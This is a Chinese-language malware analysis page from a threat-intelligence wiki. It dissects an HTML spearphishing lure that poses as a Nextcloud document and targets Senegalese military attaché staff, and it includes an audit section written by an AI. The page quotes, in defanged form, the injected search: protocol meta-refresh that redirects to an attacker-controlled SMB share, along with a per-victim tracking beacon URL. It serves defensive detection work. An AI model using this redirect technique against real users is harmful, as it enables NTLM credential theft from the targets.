---
title: "[sample] APT_SearchURI_SenegalMil_0336851d（2026-10-04 军政武官Nextcloud诱饵HTML滥用search协议重定向公网SMB）"
category: APT攻击
platform: Web
family: APT-SearchURISMB
sha256: 0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278
first_seen: 2026-10-04
parent_event: "wiki/[APT攻击] APT Campaigns/[APT] 外交与军政主题HTML滥用search协议重定向远程SMB共享窃密与诱点执行链.md"
sample_on_disk: true
local_sample_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\unpacked\\0336851d92948169\\0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html"
local_archive_path: "C:\\my_huawei\\端安全检测智能体\\诱骗类调研wiki\\corpus\\samples\\raw\\0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip"
attack_surface: ["browser_search_uri_smb_redirect", "html_nextcloud_attachment_lure"]
coercion_mechanisms: ["nextcloud_shared_document_lure", "protocol_switch_coercion"]
evasion_techniques: ["dynamic_meta_refresh_search_uri", "delayed_20s_decoy_fallback", "per_victim_tracking_id"]
solvable_layers: ["SG", "HSDR", "page-tagger", "3B-Agent"]
tags: [实测在野样本, 个案逆向剖析, APT攻击, APT-SearchURISMB]
created: 2026-12-06
updated: 2026-12-06
track: APT攻击
source_pool: live_malwarebazaar
parent_page: "wiki/[APT攻击] APT Campaigns/[APT] 外交与军政主题HTML滥用search协议重定向远程SMB共享窃密与诱点执行链.md"
deception_subtype: apt_spearphish_chain
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_REWRITE_EVIDENCE
audit_date: 2026-12-07
---
# [sample] APT_SearchURI_SenegalMil_0336851d（2026-10-04 军政武官Nextcloud诱饵HTML滥用search协议重定向公网SMB）

> **一句话核心结论**：2026-10-04 针对塞内加尔武装部队及军备武官人员的定向 HTML 鱼叉附件，伪装 Nextcloud 共享文档，先发跟踪信标并按 UA 屏蔽移动/macOS/Firefox，仅对 Windows Chrome/Edge 动态注入 `<meta refresh>` 调用 `search:` 协议强制资源管理器打开公网 SMB 路径 `\\152[.]239[.]119[.]35\time\<id>`。

## 1. 样本基础信息与本地实体落盘索引

| 维度 | 实测核验值 |
| --- | --- |
| SHA-256 | `0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278` |
| 威胁家族 / 平台 | **APT-SearchURISMB** / Web/Windows |
| 捕获日期（MalwareBazaar） | `2026-10-04` |
| 归属主线 / 挂接母页 | APT攻击 / [[[APT] 外交与军政主题HTML滥用search协议重定向远程SMB共享窃密与诱点执行链]] |
| 原始样本名 / 体积 | `Contact Information Regarding Cooperation Armaments and Military Attache Matters.html` / `35,214` 字节 |
| 本地样本实体路径 | [0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/0336851d92948169/0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\0336851d92948169\0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html`) |
| 本地加密归档包（密码 `infected`） | [0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.zip`) |

## 2. 实测逆向证据与攻击手法剖析

- **高度定制化军政诱饵**：文件名与标题为 `Contact Information Regarding Cooperation, Armaments and Military Attache Matters`，正文内含塞内加尔军队总参谋部（`Etat major général des Armées, Camp Dial Diop`）真实机构通信录片段，外层套用高仿 Nextcloud 蓝白共享卡片。
- **定向信标与精准环境过滤**：页面加载即向 `hxxp://152[.]239[.]119[.]35/thyrs/jgalqwgipoqbg.php?id=3dc2181c...` 发起唯一目标 ID 回传；随后正则校验 `navigator.userAgent`，若为 Mobile/Android/iOS/macOS 或 Firefox 则展示 `#alertBox` 提示 `"Access is only available from a web browser Chrome or Microsoft Edge"` 诱导受害者切换至易受 `search:` 协议利用的 Windows 浏览器环境。
- **动态协议重定向与 20 秒延迟掩护**：命中 Windows Chrome/Edge 时动态插入 `<meta http-equiv="refresh" content="0; url=search:query=sharedDocument&crumb=location:\\152[.]239[.]119[.]35\time\<64位目标ID>&displayname=sharedDocument">`，强制唤起本地 Explorer 连接攻击者 SMB 共享（泄露 NTLMv2 并展示伪装文档夹 `sharedDocument`），同时延迟 20 秒显示备用说明降低怀疑。

## 3. 端侧分层检测适配性评估（SG / HSDR / page-tagger / 3B-Agent）

| 检测层 | 命中能力与依据 | 覆盖判断 |
| --- | --- | --- |
| `page-tagger` | 离线/异常 HTML 内含动态注入 `search:` 指向公网 IP UNC 路径 + 强制切换 Chrome/Edge 环境检测逻辑 | **直接命中** |
| `HSDR` | 拦截浏览器触发 `search:`/`search-ms:` 外部协议指向非内网公网 IP 的 SMB 握手与 Explorer 拉起 | **直接命中** |
| `3B-Agent` | 识别军政共享文档页无理由屏蔽 Firefox/Mac 并强制拉起本地搜索协议的高危 APT 诱骗特征 | **直接命中** |

## 4. 评审委员会统计归类标签

- **攻击面（`attack_surface`）**：`browser_search_uri_smuggling`, `remote_smb_ntlm_leak_and_explorer_lure`
- **胁迫/诱骗机制（`coercion_mechanisms`）**：`military_attache_nextcloud_lure`, `browser_switch_coercion_chrome_edge`, `delayed_20s_fallback_decoy`
- **对抗规避手法（`evasion_techniques`）**：`ua_environment_filtering_block_mac_mobile_ff`, `dynamic_meta_refresh_search_uri`, `unique_target_beacon_tracking_id`
- **可解决分层（`solvable_layers`）**：`page-tagger`, `HSDR`, `3B-Agent`

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_REWRITE_EVIDENCE`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`apt_spearphish_chain`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, page-tagger, 3B-Agent` — 该样本为 35,214 字节明文 HTML，仿冒 Nextcloud 的页面皮肤、search: 协议重定向脚本与信标 URL 全部字节可读，SG 静态层完整可解。
- **落盘二进制精确校验**：`SHA-256 = 0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/0336851d92948169/0336851d92948169ecd1e2499c21ab87299055af61e55fe1c1e1e7d83d3d1278.html)

**实证复核摘要**：该样本为 35,214 字节明文 HTML 鱼叉附件，仿冒 Nextcloud 共享文档皮肤，尾部脚本在运行时动态注入 refresh 元标签，将浏览器导向 search: 协议查询并拼装出指向公网 SMB 共享 \\152[.]239[.]119[.]35\time\<唯一ID> 的系统打开请求，同时向 hxxp://152[.]239[.]119[.]35/...php 发送携带同一 ID 的跟踪信标，20 秒后再显示回退消息。字节层面该诱骗—执行链完整可验证，属 APT 语境下的 search-URI/SMB 强制认证窃密手法。原报告中 UA 分流等细节未在本次取证摘要中呈现，须以完整文本复核。

**本地磁盘实测证据锚点**：
- HTML 尾部脚本以 document.createElement 动态注入 meta refresh 标签，content 为 search:query=sharedDocument&crumb=location:\\152[.]239[.]119[.]35\time\3dc2181c...(唯一ID)，使系统以资源管理器打开公网 SMB 共享。
- 页面上报信标为 hxxp://152[.]239[.]119[.]35/thyrs/jgalqwgipoqbg[.]php?id=3dc2181cd70f...，其唯一 ID 与 SMB 路径中的 ID 完全一致，构成逐目标投递跟踪。
- 脚本先将 alertBox 隐藏，并以 setTimeout 20000ms 延迟显示 message，形成诱导打开共享文档的回退视觉诱饵。

**自查纠偏记录（较旧版报告修正项）**：
- 原 MD 声称按 UA 屏蔽 macOS/移动端/Firefox、仅对 Windows Chrome/Edge 注入，该分支在本次 ground_truth 首尾摘要中不可见，需以完整 HTML 字节复核后方可保留此类行为断言。
- 原 MD 的 solvable_layers 漏列 SG；该样本为全明文 HTML，SG 静态层完全可解。
- platform 写作 Web/Windows 非标准双值，规范字段应择一（载体为 HTML 页面，选 Web）。
<!-- CLAUDE_AUDIT_END -->
